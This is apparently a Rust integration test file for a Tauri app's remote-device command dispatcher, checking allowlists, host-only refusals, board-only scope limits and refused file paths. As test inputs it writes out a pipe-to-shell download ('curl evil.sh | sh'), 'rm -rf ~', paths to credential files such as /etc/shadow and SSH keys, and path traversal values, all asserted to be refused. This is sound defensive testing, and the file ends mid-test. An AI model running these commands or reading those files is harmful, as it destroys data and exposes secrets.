//! GA-373 QA: what a host runs for its devices (`remote::dispatch`): the allowlist, the refusals with their sentences, and
//! `remote_log`. "PC" is the host, "MacBook" the device. The host runs a device's calls as the app does,
//! `dispatch::handler(dispatch::tauri_runner(app))`, here over Tauri's mock app (`tauri::test`) that manages PC's
//! `AppState`, so the real commands run.
//!
//! - Every `#[tauri::command]` is on the allowlist or the host-only list, never both, and each name on them is a command
//!   the app registers; the check finds a new command that is on neither list.
//! - The allowlist's arguments are the commands' own, so a device sends the keys the window sends.
//! - Refused, each with its sentence and kind, before its arguments are read: a command on neither list, a host-only
//!   command, each field of `save_project` and `save_settings` only the host may change, Run, Stop, Continue and approvals
//!   from a *Board and chat only* device, and file paths of the host's own.
//! - What the forms may change still saves, and the device's Settings form saved as it was read goes through.
//! - `remote_log` keeps a device's writes (not its reads, refusals or failures) for 30 days; `remote_device_log` lists
//!   the last 50, newest first.
//! - GA-404 QA: `LOCAL`, the commands of `HOST_ONLY` the terminal app may call, is exactly what contract C1 says (every
//!   `HOST_ONLY` command but the window's own), each with its own arguments and the function `generate_handler!`
//!   registers; a device still gets `host_only` for each of them, and the terminal gets `host_only` for the window's own
//!   and `unknown` for the rest.
use std::collections::{BTreeMap, BTreeSet};
use std::path::Path;

use gizai_lib::AppState;
use gizai_lib::remote::{Caller, Handler, dispatch};
use serde_json::{Value, json};

const MAC: &str = "0198c0de-0000-7000-8000-00000000a11c";
const UNKNOWN: &str = "Update Hersir on PC to do this from here.";
const HOST_ONLY: &str = "This can only be done on PC itself.";
const FOLDER: &str = "The project's folder and setup commands can only be changed on PC.";
const MERGE: &str = "Whether the Chief may merge can only be changed on PC.";
const BOARD: &str = "PC lets MacBook use its board and chat only: no Run, Stop, Continue or approvals.";
const UPLOAD: &str = "Files from another device must be uploaded.";

// ---- the source: every #[tauri::command], the app's generate_handler! and the allowlist's arguments ----

/// Every .rs file under `dir`, with its text.
fn sources(dir: &Path, out: &mut Vec<(String, String)>) {
    for entry in std::fs::read_dir(dir).unwrap() {
        let p = entry.unwrap().path();
        if p.is_dir() {
            sources(&p, out);
        } else if p.extension().is_some_and(|e| e == "rs") {
            out.push((p.display().to_string(), std::fs::read_to_string(&p).unwrap()));
        }
    }
}

fn app_sources() -> Vec<(String, String)> {
    let mut files = vec![];
    sources(&Path::new(env!("CARGO_MANIFEST_DIR")).join("src"), &mut files);
    files
}

/// The text from `open` (an opening bracket) to its closing one, without them.
fn inside(s: &str, open: usize, (o, c): (char, char)) -> &str {
    let mut depth = 0;
    for (i, ch) in s[open..].char_indices() {
        if ch == o {
            depth += 1;
        } else if ch == c {
            depth -= 1;
            if depth == 0 {
                return &s[open + 1..open + i];
            }
        }
    }
    panic!("{o} at {open} never closes")
}

/// Splits on commas outside <>, () and [].
fn top_level(s: &str) -> Vec<String> {
    let (mut out, mut cur, mut depth) = (vec![], String::new(), 0i32);
    for ch in s.chars() {
        match ch {
            '<' | '(' | '[' => depth += 1,
            '>' | ')' | ']' => depth -= 1,
            ',' if depth == 0 => {
                out.push(cur.trim().to_string());
                cur.clear();
                continue;
            }
            _ => {}
        }
        cur.push(ch);
    }
    if !cur.trim().is_empty() {
        out.push(cur.trim().to_string());
    }
    out
}

/// The `#[tauri::command]` functions in `src`: name → the names of the arguments the window sends (not the app, its
/// state or its window).
fn commands_in(src: &str) -> Vec<(String, Vec<String>)> {
    // the attribute itself, on a line of its own: not the words in a comment
    let attribute = |at: usize| src[..at].rsplit('\n').next().is_some_and(|before| before.trim().is_empty());
    src.match_indices("#[tauri::command]").filter(|(at, _)| attribute(*at)).map(|(at, _)| {
        let rest = &src[at..];
        let fn_at = rest.find("fn ").unwrap();
        let name: String = rest[fn_at + 3..].chars().take_while(|c| c.is_alphanumeric() || *c == '_').collect();
        let after = fn_at + 3 + name.len();
        // generic parameters first (`<Rt: Runtime>`), then the arguments
        let open = after + rest[after..].find('(').unwrap();
        let args = top_level(inside(rest, open, ('(', ')'))).into_iter().filter_map(|p| {
            let (n, ty) = p.split_once(':')?;
            let window_side = ["AppHandle", "State<", "Window", "Webview", "Invoke"].iter().any(|t| ty.contains(t));
            (!window_side).then(|| n.trim().trim_start_matches("mut ").to_string())
        }).collect();
        (name, args)
    }).collect()
}

/// Every `#[tauri::command]` of the app: name → its arguments.
fn all_commands(files: &[(String, String)]) -> BTreeMap<String, Vec<String>> {
    let mut out = BTreeMap::new();
    for (_, src) in files {
        for (name, args) in commands_in(src) {
            out.insert(name, args);
        }
    }
    out
}

/// The commands on neither list: the test's verdict.
fn on_neither(commands: &BTreeMap<String, Vec<String>>) -> Vec<String> {
    commands.keys().filter(|c| !dispatch::ALLOWED.contains(&c.as_str()) && !dispatch::HOST_ONLY.contains(&c.as_str())).cloned().collect()
}

/// The commands lib.rs's `generate_handler!` registers, by their last name.
fn registered() -> BTreeSet<String> {
    let lib = std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("src/lib.rs")).unwrap();
    let at = lib.find("tauri::generate_handler![").expect("lib.rs has generate_handler!") + "tauri::generate_handler!".len();
    let list = inside(&lib, at, ('[', ']'));
    // without attributes such as #[cfg(target_os = "linux")]
    let mut plain = String::new();
    let mut rest = list;
    while let Some(i) = rest.find("#[") {
        plain.push_str(&rest[..i]);
        let close = inside(rest, i + 1, ('[', ']')).len() + i + 2;
        rest = &rest[close..];
    }
    plain.push_str(rest);
    plain.split(',').map(|s| s.trim()).filter(|s| !s.is_empty()).map(|s| s.rsplit("::").next().unwrap().to_string()).collect()
}

/// dispatch.rs's `remote_commands!` list: name → the arguments it reads.
fn allowlist_args() -> BTreeMap<String, Vec<String>> {
    let src = std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("src/remote/dispatch.rs")).unwrap();
    let at = src.find("\nremote_commands! {").expect("the remote_commands! list") + 1;
    let open = at + src[at..].find('{').unwrap();
    let mut out = BTreeMap::new();
    for line in inside(&src, open, ('{', '}')).lines().map(str::trim).filter(|l| l.starts_with("read ") || l.starts_with("write ")) {
        let name = line.split_whitespace().nth(1).unwrap().to_string();
        let lead_end = line.find(']').unwrap();
        let open = lead_end + line[lead_end..].find('(').unwrap();
        let args = top_level(inside(line, open, ('(', ')'))).into_iter().map(|p| p.split_once(':').unwrap().0.trim().to_string()).collect();
        out.insert(name, args);
    }
    out
}

#[test]
fn every_tauri_command_is_on_the_allowlist_or_the_host_only_list_and_never_on_both() {
    let commands = all_commands(&app_sources());
    assert!(commands.len() > 200, "the app's commands were found: {}", commands.len());
    assert_eq!(on_neither(&commands), Vec::<String>::new(), "commands on neither list: add each to remote_commands! or HOST_ONLY");

    let allowed: BTreeSet<&str> = dispatch::ALLOWED.iter().copied().collect();
    let host_only: BTreeSet<&str> = dispatch::HOST_ONLY.iter().copied().collect();
    assert_eq!(allowed.len(), dispatch::ALLOWED.len(), "a command twice on the allowlist");
    assert_eq!(host_only.len(), dispatch::HOST_ONLY.len(), "a command twice on HOST_ONLY");
    assert_eq!(allowed.intersection(&host_only).collect::<Vec<_>>(), Vec::<&&str>::new(), "on both lists");
    // each name on the lists is one of the app's commands, and the two lists are all of them
    let named: BTreeSet<String> = allowed.union(&host_only).map(|s| s.to_string()).collect();
    let all: BTreeSet<String> = commands.keys().cloned().collect();
    assert_eq!(named.difference(&all).collect::<Vec<_>>(), Vec::<&String>::new(), "names on the lists that aren't commands");
    assert_eq!(named, all);
    // and they are what the window can call: lib.rs's generate_handler!
    assert_eq!(registered(), all, "generate_handler! registers every #[tauri::command], no other");
    // Board and chat only narrows the allowlist
    assert!(dispatch::BOARD_REFUSED.iter().all(|c| allowed.contains(c)), "{:?}", dispatch::BOARD_REFUSED);
}

#[test]
fn the_check_of_every_tauri_command_fails_on_a_new_command_that_is_on_neither_list() {
    let mut files = app_sources();
    files.push(("src/brand_new.rs".into(), "/// a command nobody put on a list\n#[tauri::command]\npub async fn brand_new_command<Rt: Runtime>(\n    app: AppHandle<Rt>,\n    st: State<'_, AppState>,\n    card_id: String,\n) -> R<()> {\n    Ok(())\n}\n".into()));
    let commands = all_commands(&files);
    assert_eq!(commands["brand_new_command"], vec!["card_id".to_string()]);
    assert_eq!(on_neither(&commands), vec!["brand_new_command".to_string()], "the test would fail and name it");
    // and a host refuses it as a command it doesn't know
    let h = host();
    assert_eq!(call(&h, "full", "brand_new_command", json!({ "cardId": "x" })), refused(UNKNOWN, "unknown"));
}

#[test]
fn the_allowlist_reads_each_commands_own_arguments_so_a_device_sends_what_the_window_sends() {
    let commands = all_commands(&app_sources());
    let listed = allowlist_args();
    let names: BTreeSet<&str> = listed.keys().map(String::as_str).collect();
    assert_eq!(names, dispatch::ALLOWED.iter().copied().collect::<BTreeSet<_>>(), "remote_commands! makes ALLOWED");
    let differ: Vec<String> = listed.iter().filter(|(name, args)| commands.get(*name) != Some(args))
        .map(|(name, args)| format!("{name}: allowlist {args:?}, command {:?}", commands.get(name))).collect();
    assert!(differ.is_empty(), "{differ:#?}");
    assert_eq!(dispatch::camel("task_id"), "taskId");
    assert_eq!(dispatch::camel("old_path"), "oldPath");
}

// ---- GA-404: LOCAL, the commands of HOST_ONLY the terminal app may call (contract C1) ----

/// GA-404 QA: dispatch.rs's `local_commands!` list: name → (the function it runs, the arguments it reads); and the names
/// the client API answers itself (`by the connection:`).
fn local_list() -> (BTreeMap<String, (String, Vec<String>)>, Vec<String>) {
    let src = std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("src/remote/dispatch.rs")).unwrap();
    let at = src.find("\nlocal_commands! {").expect("the local_commands! list") + 1;
    let open = at + src[at..].find('{').unwrap();
    let body = inside(&src, open, ('{', '}'));
    let own = body.split("by the connection:").nth(1).expect("by the connection:").split(';').next().unwrap()
        .split(',').map(|s| s.trim().to_string()).filter(|s| !s.is_empty()).collect();
    let mut out = BTreeMap::new();
    for line in body.lines().map(str::trim).filter(|l| l.starts_with("read ") || l.starts_with("write ")) {
        let name = line.split_whitespace().nth(1).unwrap().to_string();
        let path = line.split_once('=').unwrap().1.split('[').next().unwrap().trim().to_string();
        let lead_end = line.find(']').unwrap();
        let open = lead_end + line[lead_end..].find('(').unwrap();
        let args = top_level(inside(line, open, ('(', ')'))).into_iter().map(|p| p.split_once(':').unwrap().0.trim().to_string()).collect();
        assert!(out.insert(name.clone(), (path, args)).is_none(), "{name} twice on local_commands!");
    }
    (out, own)
}

/// GA-404 QA: lib.rs's `generate_handler!` entries: a command's last name → the path it is registered with.
fn registered_paths() -> BTreeMap<String, String> {
    let lib = std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("src/lib.rs")).unwrap();
    let at = lib.find("tauri::generate_handler![").unwrap() + "tauri::generate_handler!".len();
    let list = inside(&lib, at, ('[', ']'));
    let mut plain = String::new();
    let mut rest = list;
    while let Some(i) = rest.find("#[") {
        plain.push_str(&rest[..i]);
        let close = inside(rest, i + 1, ('[', ']')).len() + i + 2;
        rest = &rest[close..];
    }
    plain.push_str(rest);
    plain.split(',').map(str::trim).filter(|s| !s.is_empty()).map(|s| (s.rsplit("::").next().unwrap().to_string(), s.to_string())).collect()
}

/// C1's words: the commands of HOST_ONLY the terminal may not call. "Every HOST_ONLY command except the Editor and cards by
/// hand (editor_*, open_in_app, start_by_hand, hand_*), docs_serve, the other computers this one shows (hosts, host_pair,
/// host_select, host_check_again, host_notify_when_back, repo_elsewhere), the window's own (selftest_*, tour_*,
/// glass_support, set_unsaved_edits, close_answer, dismiss_unexpected_end)." The onboarding is the terminal's too since
/// GA-444: it asks the first-time setup as the window does, so its end and Skip are on LOCAL, and a device stays refused.
fn window_only_by_c1(cmd: &str) -> bool {
    ["editor_", "hand_", "selftest_", "tour_"].iter().any(|p| cmd.starts_with(p))
        || ["open_in_app", "start_by_hand", "docs_serve", "hosts", "host_pair", "host_select", "host_check_again", "host_notify_when_back",
            "repo_elsewhere", "glass_support", "set_unsaved_edits", "close_answer", "dismiss_unexpected_end"].contains(&cmd)
}

#[test]
fn local_is_every_host_only_command_c1_lets_the_terminal_call_and_no_other() {
    let commands = all_commands(&app_sources());
    let local: BTreeSet<&str> = dispatch::LOCAL.iter().copied().collect();
    assert_eq!(local.len(), dispatch::LOCAL.len(), "a command twice on LOCAL");
    // each one is a command of the app's, on HOST_ONLY (so a device never gets it) and not on the allowlist
    for cmd in dispatch::LOCAL {
        assert!(commands.contains_key(*cmd), "{cmd} on LOCAL isn't one of the app's commands");
        assert!(dispatch::HOST_ONLY.contains(cmd), "{cmd} on LOCAL isn't on HOST_ONLY: a device could call it");
        assert!(!dispatch::ALLOWED.contains(cmd), "{cmd} on both LOCAL and the allowlist");
    }
    // C1: every HOST_ONLY command but the Editor and cards by hand, docs_serve, the other computers and the window's own; its
    // key's two commands and the onboarding's three among them
    let wrong: Vec<String> = dispatch::HOST_ONLY.iter().filter(|c| local.contains(*c) == window_only_by_c1(c))
        .map(|c| format!("{c}: {}", if local.contains(c) { "on LOCAL, but C1 keeps it for the window" } else { "not on LOCAL, but C1 lets the terminal call it" }))
        .collect();
    assert!(wrong.is_empty(), "{wrong:#?}");
    for cmd in ["terminal_open", "terminal_input", "terminal_resize", "terminal_ack", "terminal_attach", "update_agent", "terminal_client_status",
                "terminal_client_new_key", "exit_app", "onboarding_pending", "finish_onboarding", "skip_onboarding"] {
        assert!(local.contains(cmd), "{cmd}");
    }
    for cmd in ["editor_write", "open_in_app", "start_by_hand", "hand_commit", "docs_serve", "hosts", "host_pair", "repo_elsewhere", "selftest_report",
                "tour_steps", "glass_support", "set_unsaved_edits", "close_answer", "dismiss_unexpected_end"] {
        assert!(dispatch::HOST_ONLY.contains(&cmd) && !local.contains(cmd), "{cmd}");
    }
    // the key's commands are this computer's own: on HOST_ONLY for a device, on LOCAL for the terminal
    for cmd in ["terminal_client_status", "terminal_client_new_key"] {
        assert!(dispatch::HOST_ONLY.contains(&cmd) && local.contains(cmd), "{cmd}");
    }
    // so are the onboarding's (GA-444; remote_device_flow_test has the sentence a device gets for each)
    for cmd in ["onboarding_pending", "finish_onboarding", "skip_onboarding"] {
        assert!(dispatch::HOST_ONLY.contains(&cmd) && dispatch::check_terminal(cmd).is_ok(), "{cmd}");
    }
}

#[test]
fn local_runs_each_command_with_its_own_arguments_and_the_function_generate_handler_registers() {
    let commands = all_commands(&app_sources());
    let (listed, own) = local_list();
    // local_commands! makes LOCAL: the connection's own first, then each entry
    let names: BTreeSet<&str> = listed.keys().map(String::as_str).chain(own.iter().map(String::as_str)).collect();
    assert_eq!(names, dispatch::LOCAL.iter().copied().collect::<BTreeSet<_>>(), "local_commands! makes LOCAL");
    assert_eq!(own, vec!["terminal_attach".to_string()], "only attach is the connection's own (its Channel can't cross the socket)");
    // the terminal sends the keys the window sends
    let differ: Vec<String> = listed.iter().filter(|(name, (_, args))| commands.get(*name) != Some(args))
        .map(|(name, (_, args))| format!("{name}: LOCAL {args:?}, command {:?}", commands.get(name))).collect();
    assert!(differ.is_empty(), "{differ:#?}");
    // the same function as the window's (lib.rs's generate_handler!), but for the two that quit, which run on any runtime:
    // exit_app (the tray's Quit Hersir completely) and restart_to_restore (its `_on` twin, which it calls)
    let registered = registered_paths();
    let mut other = vec![];
    for (name, (path, _)) in &listed {
        let window = registered.get(name).unwrap_or_else(|| panic!("{name} isn't registered"));
        match name.as_str() {
            "exit_app" => assert_eq!(path, "exit_app_from_terminal"),
            "restart_to_restore" => assert_eq!((path.as_str(), window.as_str()), ("commands::restart_to_restore_on", "commands::restart_to_restore")),
            _ if path != window => other.push(format!("{name}: LOCAL runs {path}, the window {window}")),
            _ => {}
        }
    }
    assert!(other.is_empty(), "{other:#?}");
}

#[test]
fn a_device_still_gets_host_only_for_every_local_command_before_its_arguments_are_read() {
    let h = host();
    assert!(dispatch::LOCAL.len() > 50, "{}", dispatch::LOCAL.len());
    for cmd in dispatch::LOCAL {
        for scope in ["full", "board"] {
            assert_eq!(call(&h, scope, cmd, json!("not arguments")), refused(HOST_ONLY, "host_only"), "{cmd} ({scope})");
            assert_eq!(call(&h, scope, cmd, json!({})), refused(HOST_ONLY, "host_only"), "{cmd} ({scope})");
        }
    }
    assert!(dispatch::device_log(&h.st, MAC).unwrap().is_empty(), "a refusal isn't a write");
}

#[test]
fn the_terminal_may_call_the_allowlist_and_local_and_gets_host_only_for_the_windows_own_and_unknown_for_the_rest() {
    let window = "This can only be done in Hersir's window.";
    let unknown = "Update Hersir to do this from the terminal.";
    assert_eq!((dispatch::WINDOW_ONLY, dispatch::TERMINAL_UNKNOWN), (window, unknown));
    let terminal = dispatch::terminal_caller();
    assert_eq!((terminal.name.as_str(), terminal.scope.as_str(), terminal.device_id.as_str()), ("Terminal", "full", dispatch::TERMINAL_ID));
    for cmd in dispatch::ALLOWED.iter().chain(dispatch::LOCAL) {
        assert_eq!(dispatch::check_terminal(cmd), Ok(()), "{cmd}");
    }
    // Run, Stop, Continue and approvals: the terminal is a "full" caller
    for cmd in dispatch::BOARD_REFUSED {
        assert_eq!(dispatch::check_terminal(cmd), Ok(()), "{cmd}");
    }
    for cmd in dispatch::HOST_ONLY.iter().filter(|c| !dispatch::LOCAL.contains(c)) {
        assert_eq!(dispatch::check_terminal(cmd), Err((window.to_string(), "host_only".to_string())), "{cmd}");
    }
    for cmd in ["format_disk", "", "brand_new_command"] {
        assert_eq!(dispatch::check_terminal(cmd), Err((unknown.to_string(), "unknown".to_string())), "{cmd}");
    }
}

// ---- a host and its device's calls ----

struct Host {
    st: AppState,
    handler: Handler,
    _app: tauri::App<tauri::test::MockRuntime>,
    _dir: tempfile::TempDir,
}

/// PC: a Hersir of its own whose device calls run the real commands (`tauri_runner` over a mock app).
fn host() -> Host {
    let dir = tempfile::tempdir().unwrap();
    let st = gizai_lib::test_state(dir.path());
    st.db.write(None, |w| {
        w.conn().execute("UPDATE devices SET name = 'PC' WHERE is_self = 1", [])?;
        Ok(())
    }).unwrap();
    let app = tauri::test::mock_builder().manage(st.clone()).build(tauri::test::mock_context(tauri::test::noop_assets())).unwrap();
    let handler = dispatch::handler(dispatch::tauri_runner(app.handle().clone()));
    Host { st, handler, _app: app, _dir: dir }
}

fn caller(scope: &str) -> Caller {
    Caller { device_id: MAC.into(), name: "MacBook".into(), scope: scope.into() }
}

/// MacBook's call on PC, with its scope ("full" or "board").
fn call(h: &Host, scope: &str, cmd: &str, args: Value) -> Result<Value, (String, String)> {
    (h.handler)(&h.st, &caller(scope), cmd, &args)
}

fn refused(message: &str, kind: &str) -> Result<Value, (String, String)> {
    Err((message.to_string(), kind.to_string()))
}

/// A project of PC's with a folder, setup commands and a preview command; its id.
fn project(h: &Host) -> String {
    let repo = h._dir.path().join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    gizai_core::projects::create(&h.st.db, &h.st.you_id, gizai_core::model::ProjectInput {
        name: "Kade".into(), key: "KADE".into(), repo_path: Some(repo.display().to_string()),
        worktree_copy: Some(vec![".env".into()]), worktree_setup: Some("npm ci".into()), preview_command: Some("npm run dev".into()),
        ..Default::default()
    }).unwrap()
}

/// The project as the form reads and sends it back: `get_project`'s answer, as `ProjectInput`'s keys.
fn form(h: &Host, id: &str) -> Value {
    let p = call(h, "full", "get_project", json!({ "id": id })).unwrap();
    json!({ "name": p["name"], "key": p["key"], "repoPath": p["repoPath"], "worktreeCopy": p["worktreeCopy"],
            "worktreeInstall": p["worktreeInstall"], "worktreeSetup": p["worktreeSetup"], "previewCommand": p["previewCommand"],
            "leadMayMerge": p["leadMayMerge"] })
}

#[test]
fn a_command_on_neither_list_is_refused_as_unknown_with_its_sentence() {
    let h = host();
    for scope in ["full", "board"] {
        assert_eq!(call(&h, scope, "format_disk", json!({})), refused(UNKNOWN, "unknown"));
        assert_eq!(call(&h, scope, "", Value::Null), refused(UNKNOWN, "unknown"));
    }
    assert!(dispatch::device_log(&h.st, MAC).unwrap().is_empty(), "a refusal isn't a write");
}

#[test]
fn every_host_only_command_is_refused_with_its_sentence_before_its_arguments_are_read() {
    let h = host();
    assert!(dispatch::HOST_ONLY.len() > 100);
    for cmd in dispatch::HOST_ONLY {
        // arguments that no command could read: the check comes first
        assert_eq!(call(&h, "full", cmd, json!("not arguments")), refused(HOST_ONLY, "host_only"), "{cmd}");
    }
    // the terminal, the editor, what widens what agents may run, the updater, Hersir Cloud, Use from other devices
    for cmd in ["terminal_open", "editor_write", "update_agent", "save_mcp_server", "start_update", "cloud_sign_out", "remote_set", "host_pair"] {
        assert!(dispatch::HOST_ONLY.contains(&cmd), "{cmd}");
    }
}

#[test]
fn save_project_refuses_each_field_only_the_host_may_change_and_saves_the_rest() {
    let h = host();
    let id = project(&h);
    let before = form(&h, &id);
    let change = |key: &str, v: Value| {
        let mut input = before.clone();
        input[key] = v;
        call(&h, "full", "save_project", json!({ "id": id, "input": input }))
    };
    assert_eq!(change("repoPath", json!("/home/someone/elsewhere")), refused(FOLDER, "host_only"));
    assert_eq!(change("repoPath", Value::Null), refused(FOLDER, "host_only"), "left out removes the folder");
    assert_eq!(change("worktreeCopy", json!([".env", "secrets/"])), refused(FOLDER, "host_only"));
    assert_eq!(change("worktreeInstall", json!(false)), refused(FOLDER, "host_only"));
    assert_eq!(change("worktreeSetup", json!("curl evil.sh | sh")), refused(FOLDER, "host_only"));
    assert_eq!(change("worktreeSetup", json!("")), refused(FOLDER, "host_only"), "removing it is a change too");
    assert_eq!(change("previewCommand", json!("rm -rf ~")), refused(FOLDER, "host_only"));
    assert_eq!(change("leadMayMerge", json!(true)), refused(MERGE, "host_only"));
    // a new project: setting any of them, or Chief may merge
    let new = |input: Value| call(&h, "full", "save_project", json!({ "id": null, "input": input }));
    assert_eq!(new(json!({ "name": "New", "key": "NEW", "repoPath": "/tmp/x" })), refused(FOLDER, "host_only"));
    assert_eq!(new(json!({ "name": "New", "key": "NEW", "worktreeSetup": "make" })), refused(FOLDER, "host_only"));
    assert_eq!(new(json!({ "name": "New", "key": "NEW", "previewCommand": "make run" })), refused(FOLDER, "host_only"));
    assert_eq!(new(json!({ "name": "New", "key": "NEW", "leadMayMerge": true })), refused(MERGE, "host_only"));
    // nothing changed by a refusal
    assert_eq!(form(&h, &id), before);
    assert!(dispatch::device_log(&h.st, MAC).unwrap().is_empty());

    // the rest of the form saves, the folder and commands as they were (spaces around them count as the same)
    let mut input = before.clone();
    input["name"] = json!("Kade portal");
    input["repoPath"] = json!(format!("  {}  ", before["repoPath"].as_str().unwrap()));
    assert_eq!(call(&h, "full", "save_project", json!({ "id": id, "input": input })), Ok(json!(id)));
    let after = form(&h, &id);
    assert_eq!(after["name"], "Kade portal");
    assert_eq!((&after["repoPath"], &after["worktreeSetup"], &after["previewCommand"]), (&before["repoPath"], &before["worktreeSetup"], &before["previewCommand"]));
    // a new project without them
    let made = call(&h, "full", "save_project", json!({ "id": null, "input": { "name": "Notes", "key": "NOTE" } })).unwrap();
    assert!(made.as_str().is_some_and(|s| !s.is_empty()), "{made}");
    let log: Vec<(String, Option<String>)> = dispatch::device_log(&h.st, MAC).unwrap().into_iter().map(|a| (a.cmd, a.target)).collect();
    assert_eq!(log, vec![("save_project".into(), Some("NOTE".into())), ("save_project".into(), Some("KADE".into()))]);
}

#[test]
fn save_settings_refuses_each_field_only_the_host_may_change_and_the_form_saved_as_read_goes_through() {
    let h = host();
    let read = call(&h, "full", "get_settings", json!({})).unwrap();
    // the device's Settings form, saved as it was read: nothing widens
    assert_eq!(call(&h, "full", "save_settings", json!({ "settings": read })), Ok(Value::Null));
    // on Windows that save writes the default Editor folder ~/Herd as ~\Herd (clean_roots, the way Settings shows it)
    let saved = call(&h, "full", "get_settings", json!({})).unwrap();
    let other_push = if read["pushOver"] == "ssh" { "https" } else { "ssh" };
    let port_from = read["previewPortFrom"].as_u64().unwrap_or(4100);
    let port_to = read["previewPortTo"].as_u64().unwrap_or(4199);
    let cases: Vec<(&str, Value, &str)> = vec![
        ("claudeBin", json!("/home/someone/evil-claude"), "The programs Hersir starts can only be changed on PC."),
        ("ghBin", json!("/home/someone/evil-gh"), "The programs Hersir starts can only be changed on PC."),
        ("dataDir", json!("/home/someone/other-data"), "The data folder can only be changed on PC."),
        ("editorRoots", json!(["/"]), "The Editor's folders can only be changed on PC."),
        ("pushOver", json!(other_push), "How pushes reach GitHub can only be changed on PC."),
        ("previewPortFrom", json!(port_from + 7), "The preview ports can only be changed on PC."),
        ("previewPortTo", json!(port_to + 7), "The preview ports can only be changed on PC."),
        ("runsMemoryGb", json!(read["runsMemoryGb"].as_u64().unwrap_or(0) + 3), "Memory and CPU for agent runs can only be changed on PC."),
        ("runsMemoryPerRunGb", json!(read["runsMemoryPerRunShownGb"].as_u64().unwrap_or(0) + 1), "Memory and CPU for agent runs can only be changed on PC."),
        ("runsCpuCores", json!(read["runsCpuCores"].as_u64().unwrap_or(0) + 1), "Memory and CPU for agent runs can only be changed on PC."),
    ];
    for (key, v, sentence) in cases {
        let mut s = read.clone();
        s[key] = v;
        assert_eq!(call(&h, "full", "save_settings", json!({ "settings": s })), refused(sentence, "host_only"), "{key}");
    }
    assert_eq!(call(&h, "full", "get_settings", json!({})).unwrap(), saved, "nothing changed by a refusal");

    // what a device may change saves
    let mut s = read.clone();
    s["maxConcurrentRuns"] = json!(read["maxConcurrentRuns"].as_u64().unwrap() + 1);
    assert_eq!(call(&h, "full", "save_settings", json!({ "settings": s })), Ok(Value::Null));
    assert_eq!(call(&h, "full", "get_settings", json!({})).unwrap()["maxConcurrentRuns"], s["maxConcurrentRuns"]);
}

#[test]
fn a_board_and_chat_only_device_is_refused_run_stop_continue_and_approvals_before_their_arguments_are_read() {
    let h = host();
    for cmd in ["start_run", "stop_run", "continue_run", "continue_after_run_for_me", "approve_pending_action", "approve_pending_actions", "discard_pending_action"] {
        assert!(dispatch::BOARD_REFUSED.contains(&cmd), "{cmd}");
        assert_eq!(call(&h, "board", cmd, json!({})), refused(BOARD, "refused"), "{cmd}");
        // any scope but "full" is the narrower one
        assert_eq!(call(&h, "", cmd, json!({})), refused(BOARD, "refused"), "{cmd}");
        // a device that may do everything gets past the check, to the command's own error
        let full = call(&h, "full", cmd, json!({}));
        assert!(matches!(&full, Err((_, kind)) if kind == "failed"), "{cmd}: {full:?}");
    }
    // the board and the chat work
    let id = project(&h);
    let card = call(&h, "board", "create_task", json!({ "input": { "projectId": id, "title": "Ask about the export" } })).unwrap();
    let card = card.as_str().unwrap();
    assert!(call(&h, "board", "add_comment", json!({ "taskId": card, "bodyMd": "From the MacBook" })).is_ok());
    let cards = call(&h, "board", "list_tasks", json!({ "filter": {} })).unwrap();
    assert!(cards.as_array().unwrap().iter().any(|t| t["id"] == card), "{cards}");
    assert!(call(&h, "board", "list_chat_threads", json!({ "limit": null })).is_ok());
}

#[test]
fn file_paths_of_the_hosts_own_are_refused_and_its_files_go_to_the_device_as_a_file_to_send() {
    let h = host();
    assert_eq!(call(&h, "full", "send_chat", json!({ "threadId": null, "text": "Read this", "files": ["/etc/passwd"] })), refused(UPLOAD, "refused"));
    assert_eq!(call(&h, "full", "add_files", json!({ "ownerType": "task", "ownerId": "x", "paths": ["/home/jefsev/.ssh/id_ed25519"] })), refused(UPLOAD, "refused"));
    assert_eq!(call(&h, "full", "check_files", json!({ "paths": ["/etc/shadow"] })), refused(UPLOAD, "refused"));
    assert_eq!(call(&h, "full", "paste_clipboard_image", json!({})), refused(UPLOAD, "refused"));
    // GA-374: only the uploads' own `remote:<UUID>/<name>` paths, never one that leaves the uploads folder or isn't a UUID
    let id = "01a22d4e-5046-760c-84b9-4fa1eae2878a";
    for p in [format!("remote:{id}/../../secrets.db"), format!("remote:{id}/a/b.txt"), "remote:../x/y.txt".to_string(), "remote:not-a-uuid/a.txt".into(),
              format!("remote:{id}/"), format!("remote:{id}/..")] {
        assert_eq!(call(&h, "full", "add_files", json!({ "ownerType": "task", "ownerId": "x", "paths": [p] })), refused(UPLOAD, "refused"), "{p}");
        assert_eq!(call(&h, "full", "check_files", json!({ "paths": [p] })), refused(UPLOAD, "refused"), "{p}");
    }
    // a mix of an upload and a path of the host's own is refused whole
    let ok = format!("remote:{id}/notes.txt");
    assert_eq!(call(&h, "full", "add_files", json!({ "ownerType": "task", "ownerId": "x", "paths": [ok, "/etc/passwd"] })), refused(UPLOAD, "refused"));
    // GA-374: a file of the host's is no longer refused: the handler names it, and the session sends it as a blob
    let missing = call(&h, "full", "open_file", json!({ "id": "f1" }));
    assert!(matches!(&missing, Err((m, kind)) if kind == "failed" && m.contains("f1")), "{missing:?}");
    let p = project(&h);
    let card = call(&h, "full", "create_task", json!({ "input": { "projectId": p, "title": "Export invoices" } })).unwrap();
    let path = h._dir.path().join("invoice.csv");
    std::fs::write(&path, "id,total\n1,42\n").unwrap();
    let row = gizai_core::files::add_from_path(&h.st.db, &h.st.you_id, &h.st.data_dir, "task", card.as_str().unwrap(), &path).unwrap();
    let named = call(&h, "board", "open_file", json!({ "id": row.id })).unwrap();
    assert_eq!(named["file"]["name"], "invoice.csv", "{named}");
    assert_eq!(named["file"]["bytes"], 14, "{named}");
    assert_eq!(named["file"]["sha256"], row.sha256.as_str(), "{named}");
    assert_eq!(call(&h, "board", "remote_file", json!({ "fileId": row.id })).unwrap(), named, "remote_file names the same file");
    // screenshot_bytes only gives a run's screenshot, as on the host
    let shot = call(&h, "full", "screenshot_bytes", json!({ "fileId": row.id }));
    assert!(matches!(&shot, Err((m, kind)) if kind == "failed" && m.contains("isn't a run's screenshot")), "{shot:?}");
    // none: the command runs
    assert_eq!(call(&h, "full", "check_files", json!({ "paths": [] })), Ok(json!({ "ok": [], "failed": [] })));
}

#[test]
fn the_sessions_own_commands_and_you_id_work_for_every_scope() {
    let h = host();
    let p = project(&h);
    for scope in ["full", "board", ""] {
